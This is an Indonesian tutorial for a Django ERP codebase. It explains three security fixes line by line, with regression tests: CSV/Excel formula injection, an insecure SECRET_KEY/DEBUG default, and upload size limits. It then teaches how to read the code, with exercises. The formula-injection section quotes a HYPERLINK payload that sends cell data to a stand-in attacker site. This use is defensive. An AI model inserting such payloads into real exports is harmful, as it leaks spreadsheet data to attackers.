# Belajar Membaca Kode ERP GACOR

Dokumen ini punya dua bagian:

1. **Tiga perbaikan keamanan** (18 Desember 2026), dijelaskan baris per baris.
2. **Cara membaca kode proyek ini** dari nol, dengan latihan dan jawabannya.

Dokumen lain:
- [PENJELASAN-KODE.md](PENJELASAN-KODE.md): isi setiap folder, file, dan fungsi.
- [CEK-KEAMANAN.md](CEK-KEAMANAN.md): hasil pemeriksaan keamanan lengkap.

---

## Bagian 1: Tiga perbaikan keamanan

### Cara kerjanya: tes dulu, baru perbaiki

Setiap perbaikan dikerjakan dengan langkah berikut:

1. Tulis tes yang mencoba "menyerang" aplikasi.
2. Jalankan tesnya. Tes **gagal**, dan itu bukti masalahnya nyata.
3. Perbaiki kodenya.
4. Jalankan tes lagi. Tes **lulus**.
5. Tesnya disimpan selamanya. Kalau suatu hari ada perubahan yang tidak sengaja membuka celah itu lagi, tesnya akan gagal dan langsung ketahuan.

Hasil saat tes baru pertama kali dijalankan, sebelum ada perbaikan:

```
FAIL: test_export_writes_formula_like_names_as_text
AssertionError: 'f' != 's'
FAIL: test_unreadable_file_is_removed_from_disk
AssertionError: Lists differ: ['rusak.xlsx'] != []
FAIL: test_production_without_secret_key_refuses_to_start
ERROR: test_file_over_size_limit_is_rejected_before_saving
```

Setelah diperbaiki, seluruh 59 tes lulus.

Cara menjalankan semua tes sendiri:

```powershell
.venv\Scripts\activate
python manage.py test apps
```

Hanya satu tes tertentu:

```powershell
python manage.py test apps.analytics.tests.SegmentationTests.test_export_writes_formula_like_names_as_text
```

Pola penulisannya: `app.tests.NamaKelas.nama_tes`.

---

### Perbaikan 1: Formula berbahaya di ekspor Excel

**Masalahnya.** Saat ekspor segmen pelanggan, nama pelanggan ditulis ke file Excel. Library `openpyxl` menganggap teks yang diawali `=` sebagai **formula**. Misalnya peran Admin mengisi nama pelanggan seperti ini:

```
=HYPERLINK("http://situs-penyerang/?d="&C2,"Klik")
```

Ketika Manajer membuka file ekspor, sel itu menjadi tautan aktif. Kalau diklik, isi sel C2 terkirim ke situs penyerang.

**Lokasi perbaikan:** [apps/analytics/views.py](../apps/analytics/views.py)

```python
def _force_text(cells) -> None:
    for cell in cells:
        if isinstance(cell.value, str):
            cell.data_type = "s"
```

| Baris | Arti |
| --- | --- |
| `def _force_text(cells)` | Membuat fungsi bernama `_force_text` yang menerima `cells`, yaitu sekumpulan sel Excel. Garis bawah `_` di depan nama artinya fungsi ini hanya dipakai di file ini |
| `-> None` | Fungsi ini tidak mengembalikan nilai apa pun. Tugasnya hanya mengubah sel |
| `for cell in cells:` | Ulangi untuk setiap sel |
| `if isinstance(cell.value, str):` | Kalau isi sel berupa teks. Angka dan tanggal dilewati |
| `cell.data_type = "s"` | Tandai sel sebagai teks (`s` = *string*). Tanpa ini, teks berawalan `=` menjadi formula (`f`) |

Fungsi itu dipanggil tepat setelah satu baris pelanggan ditulis:

```python
ws.append([c.code, c.name, c.phone, ...])   # tulis satu baris ke sheet
_force_text(ws[ws.max_row])                 # paksa semua teks di baris itu jadi teks
```

`ws.max_row` adalah nomor baris terakhir, yaitu baris yang barusan ditulis.

**Tes penjaga:** `test_export_writes_formula_like_names_as_text` di [apps/analytics/tests.py](../apps/analytics/tests.py). Tes ini:
1. Menjalankan segmentasi.
2. Mengganti nama satu pelanggan dengan formula `HYPERLINK`.
3. Mengekspor file, lalu membukanya lagi.
4. Memastikan sel nama itu bertipe `"s"` (teks).

---

### Perbaikan 2: SECRET_KEY dan DEBUG

**Masalahnya.**
- `SECRET_KEY` adalah kunci untuk menandatangani session login. Kalau di server variabel ini lupa diisi, aplikasi memakai kunci cadangan yang tertulis di kode. Siapa pun yang membaca kode bisa memalsukan login.
- `DEBUG` bawaannya menyala. Di server, halaman error akan menampilkan potongan kode dan pengaturan.

**Lokasi perbaikan:** [config/settings.py](../config/settings.py)

```python
DEBUG = env_bool("DEBUG", False)
SECRET_KEY = os.environ.get("SECRET_KEY", "")
if not SECRET_KEY:
    if not DEBUG:
        raise ImproperlyConfigured("SECRET_KEY wajib diisi di production. Lihat .env.example.")
    SECRET_KEY = "dev-only-ganti-di-production"
```

| Baris | Arti |
| --- | --- |
| `env_bool("DEBUG", False)` | Baca `DEBUG` dari `.env`. Kalau tidak ada, anggap `False` (mode aman). Sebelumnya bawaannya `True` |
| `os.environ.get("SECRET_KEY", "")` | Ambil `SECRET_KEY`. Kalau tidak ada, pakai teks kosong |
| `if not SECRET_KEY:` | Kalau kuncinya kosong... |
| `if not DEBUG: raise ...` | ...dan sedang di server (bukan mode debug), **hentikan aplikasi** dengan pesan error. Lebih baik gagal start daripada jalan dengan kunci yang diketahui semua orang |
| `SECRET_KEY = "dev-only..."` | ...dan sedang di laptop (mode debug), boleh pakai kunci cadangan |

Di laptop tidak ada yang berubah, karena `.env` sudah berisi `DEBUG=true` dan `SECRET_KEY`.

Ditambahkan juga file [.env.example](../.env.example) sebagai contoh isi `.env`. Untuk membuat kunci acak:

```powershell
python -c "from django.core.management.utils import get_random_secret_key; print(get_random_secret_key())"
```

**Tes penjaga:** `ProductionSettingsTests` di [apps/core/tests.py](../apps/core/tests.py). Tes ini menjalankan Django di proses terpisah dua kali:
- Dengan `DEBUG=false` tanpa kunci: harus gagal dengan pesan "SECRET_KEY wajib diisi".
- Dengan `DEBUG=false` dan ada kunci: harus berhasil.

---

### Perbaikan 3: Batas ukuran unggahan impor

**Masalahnya.**
- Tidak ada batas ukuran file. Seseorang bisa mengunggah file raksasa sampai disk atau memori server penuh.
- Kalau file ditolak karena rusak, data impornya dihapus dari database, tetapi file fisiknya tetap tertinggal di folder `media/`.

**Lokasi perbaikan:** [apps/imports/views.py](../apps/imports/views.py)

```python
MAX_UPLOAD_BYTES = 10 * 1024 * 1024   # 10 MB

class UploadForm(forms.Form):
    ...
    def clean_file(self):
        f = self.cleaned_data["file"]
        if f.size > MAX_UPLOAD_BYTES:
            raise forms.ValidationError(f"Ukuran file maksimal {MAX_UPLOAD_BYTES // (1024 * 1024)} MB.")
        return f
```

| Baris | Arti |
| --- | --- |
| `MAX_UPLOAD_BYTES = 10 * 1024 * 1024` | Nama huruf besar semua adalah **konstanta**, yaitu nilai tetap. 1 MB = 1024 × 1024 byte |
| `def clean_file(self):` | Django otomatis memanggil fungsi `clean_<nama_field>` saat form dicek. Nama field-nya `file`, jadi fungsinya `clean_file` |
| `self.cleaned_data["file"]` | File yang sudah lolos pengecekan dasar |
| `if f.size > MAX_UPLOAD_BYTES:` | Kalau ukurannya lebih dari 10 MB... |
| `raise forms.ValidationError(...)` | ...tampilkan pesan error di bawah kotak unggah. File tidak disimpan sama sekali |
| `//` | Pembagian bulat: `10485760 // 1048576` = `10` |
| `return f` | File lolos dan dikembalikan ke form |

Lalu, saat file ternyata rusak:

```python
except services.FileReadError as e:
    job.file.delete(save=False)   # hapus file fisik di folder media/
    job.delete()                  # hapus baris di database
```

Sebelumnya hanya ada `job.delete()`, padahal perintah itu tidak menghapus file di disk.

**Tes penjaga** di [apps/imports/tests.py](../apps/imports/tests.py):
- `test_file_over_size_limit_is_rejected_before_saving`: batas diperkecil sementara menjadi 10 byte dengan `mock.patch`, supaya tes tidak perlu membuat file 10 MB. Lalu dipastikan pesan "Ukuran file maksimal" muncul dan tidak ada data impor yang tersimpan.
- `test_unreadable_file_is_removed_from_disk`: mengunggah file bernama `rusak.xlsx` yang isinya bukan Excel, lalu memastikan tidak ada file `rusak*` yang tertinggal di folder media.

---

## Bagian 2: Cara membaca kode proyek ini

### Langkah 1: Mulai dari URL, ikuti alurnya ke dalam

Setiap fitur di proyek ini mengikuti urutan yang sama:

```
urls.py  ->  views.py  ->  services.py  ->  models.py
(alamat)     (halaman)     (logika bisnis)   (tabel database)
```

Contoh: apa yang terjadi saat tombol **Posting** faktur ditekan?

1. Buka [apps/sales/urls.py](../apps/sales/urls.py) dan cari `posting/`:
   ```python
   path("<int:pk>/posting/", views.invoice_post, name="post"),
   ```
   Alamat `/penjualan/5/posting/` dijalankan oleh fungsi `invoice_post` dengan `pk=5`.
2. Buka [apps/sales/views.py](../apps/sales/views.py), fungsi `invoice_post`. Saat tombol ditekan (`request.method == "POST"`), view memanggil `services.post_invoice(invoice, request.user)`.
3. Buka [apps/sales/services.py](../apps/sales/services.py), fungsi `post_invoice`. Logika utamanya ada di sini:
   - `stock.issue(...)` mengurangi stok.
   - `post_journal(...)` membuat jurnal.
4. Lanjutkan ke [apps/inventory/services.py](../apps/inventory/services.py) (`issue`) dan [apps/accounting/services.py](../apps/accounting/services.py) (`post_journal`).

### Langkah 2: Baca baris di atas `def` dulu

```python
@require_POST
@role_required("finance")
def invoice_payment(request, pk):
```

Baris berawalan `@` disebut **dekorator**, yaitu penjaga di depan fungsi. Kalau syaratnya tidak terpenuhi, isi fungsi tidak pernah dijalankan.

| Dekorator | Arti |
| --- | --- |
| `@require_POST` | Hanya menerima kiriman form, bukan buka halaman biasa |
| `@company_required` | Wajib login dan punya perusahaan aktif |
| `@role_required("finance")` | Hanya peran yang boleh masuk area finance (Owner, Manajer, Finance) |
| `@transaction.atomic` | Semua langkah di dalam fungsi berhasil semua, atau batal semua |

### Langkah 3: Baca penjelasan yang ditulis di kode

```python
def issue(company, user, *, product, warehouse, qty, ...) -> Decimal:
    """Kurangi stok. Mengembalikan harga pokok per unit yang dipakai."""
```

- Teks di antara `"""..."""` disebut **docstring**. Isinya menjelaskan *apa* tugas fungsi.
- Komentar `#` biasanya menjelaskan *kenapa* kode ditulis begitu.
- `-> Decimal` artinya fungsi ini mengembalikan angka desimal.
- Tanda `*` di daftar parameter artinya semua parameter sesudahnya wajib ditulis dengan nama, misalnya `issue(c, u, product=p, warehouse=w, qty=5, ...)`. Ini mencegah salah urutan.

### Langkah 4: Kenali pola yang sering muncul

| Kamu lihat | Artinya |
| --- | --- |
| `Model.objects.for_company(request.company)` | Ambil data milik perusahaan aktif saja |
| `.filter(status="draft")` | Cari semua data yang cocok dengan syarat |
| `.get(pk=5)` | Ambil tepat satu data. Error kalau tidak ada atau lebih dari satu |
| `.first()` | Ambil data pertama, atau `None` kalau kosong |
| `.exists()` | `True`/`False`: ada datanya atau tidak |
| `.select_related("customer")` | Ambil data pelanggan sekaligus, supaya query ke database lebih sedikit |
| `select_for_update()` | Kunci baris supaya tidak diubah dua orang bersamaan |
| `get_object_or_404(...)` | Ambil satu data. Kalau tidak ada, tampilkan halaman 404 |
| `raise SesuatuError(...)` | Hentikan proses dan laporkan masalah |
| `try: ... except X as e: ...` | Coba jalankan. Kalau muncul error X, jalankan bagian `except` |
| `render(request, "file.html", {...})` | Tampilkan halaman HTML dengan data di dalam `{...}` |
| `redirect("sales:detail", pk=5)` | Pindah ke halaman lain |
| `messages.success(request, "...")` | Tampilkan notifikasi hijau di halaman berikutnya |
| `request.POST or None` | Isi form dari kiriman pengguna. Kalau baru buka halaman, form kosong |
| `Decimal("0.01")` | Angka desimal yang tepat untuk uang. `float` bisa meleset di sen terakhir |

### Langkah 5: Pakai tes sebagai contoh pemakaian

File `tests.py` adalah contoh nyata cara memakai sebuah fungsi dan hasil yang diharapkan. Bacalah tes yang namanya menjelaskan alur:

| Tes | Yang dipelajari |
| --- | --- |
| `test_full_product_import_with_bad_rows_and_upsert` ([imports/tests.py](../apps/imports/tests.py)) | Seluruh alur impor: unggah, petakan, validasi, simpan, dan update data yang sudah ada |
| `test_signup_then_create_company_makes_owner` ([core/tests.py](../apps/core/tests.py)) | Daftar akun sampai menjadi Owner |
| `test_forged_session_company_is_ignored` ([core/tests.py](../apps/core/tests.py)) | Kenapa pengguna tidak bisa masuk ke perusahaan lain |
| `test_segments_match_planted_patterns` ([analytics/tests.py](../apps/analytics/tests.py)) | Data contoh dengan 4 pola pelanggan, dan bukti K-Means menemukannya kembali |

Membaca tes:
- `self.assertEqual(a, b)`: tes gagal kalau `a` tidak sama dengan `b`.
- `self.assertContains(resp, "teks")`: halaman harus berisi teks itu.
- `self.client.post(url, data)`: pura-pura menjadi browser yang mengirim form.

### Langkah 6: Jalankan dan lihat sendiri

Cara tercepat untuk paham adalah mencoba langsung:

```powershell
python manage.py seed_demo
python manage.py runserver
```

Lalu login sebagai `owner` dengan password `demo12345`. Buka satu halaman, lalu cari kodenya lewat `urls.py`.

Untuk mencoba kode di terminal:

```powershell
python manage.py shell
```

```python
from apps.master.models import Product
Product.objects.count()
Product.objects.filter(sell_price__gt=100000).values_list("name", "sell_price")[:5]
```

`sell_price__gt=100000` artinya harga jual lebih besar dari 100.000 (`gt` = *greater than*).

---

## Latihan

**Latihan 1.** Baca fungsi `receive` di [apps/inventory/services.py](../apps/inventory/services.py). Stok sekarang 10 pcs dengan harga rata-rata Rp 40.000. Masuk 10 pcs dengan harga Rp 50.000. Berapa `avg_cost` yang baru?

**Latihan 2.** Peran **Manajer** membuka `/penjualan/baru/`. Apa yang terjadi? Petunjuk: lihat dekorator di atas `invoice_form`, lalu cari `"transactions"` di `AREA_ROLES`.

**Latihan 3.** Faktur berisi 3 pcs @ Rp 100.000 dengan diskon 10%. Berapa `line_total`? Petunjuk: lihat property `line_total` di [apps/sales/models.py](../apps/sales/models.py).

**Latihan 4.** Saat posting faktur, stok baris kedua ternyata kurang. Apakah stok baris pertama tetap berkurang? Petunjuk: perhatikan dekorator di atas `post_invoice`.

### Jawaban

<details>
<summary>Klik untuk melihat jawaban</summary>

**1.** Nilai lama = 10 × 40.000 = 400.000. Nilai masuk = 10 × 50.000 = 500.000. Total 900.000 ÷ 20 pcs = **Rp 45.000**. Di kode:
```python
total_value = bal.qty_on_hand * bal.avg_cost + qty * unit_cost   # 400.000 + 500.000
bal.qty_on_hand += qty                                           # 20
bal.avg_cost = (total_value / bal.qty_on_hand)...                # 45.000
```

**2.** `invoice_form` dijaga `@role_required("transactions")`. Di `AREA_ROLES`, area `"transactions"` hanya untuk Owner dan Admin. Manajer mendapat **error 403 (Forbidden)**.

**3.** Kotor = 3 × 100.000 = 300.000. Diskon = 300.000 × 10 ÷ 100 = 30.000. `line_total` = **Rp 270.000**.

**4.** **Tidak.** `post_invoice` memakai `@transaction.atomic`. Saat `stock.issue` di baris kedua memunculkan `InsufficientStock`, semua perubahan sebelumnya ikut dibatalkan, termasuk pengurangan stok baris pertama. Faktur tetap berstatus draft.

</details>
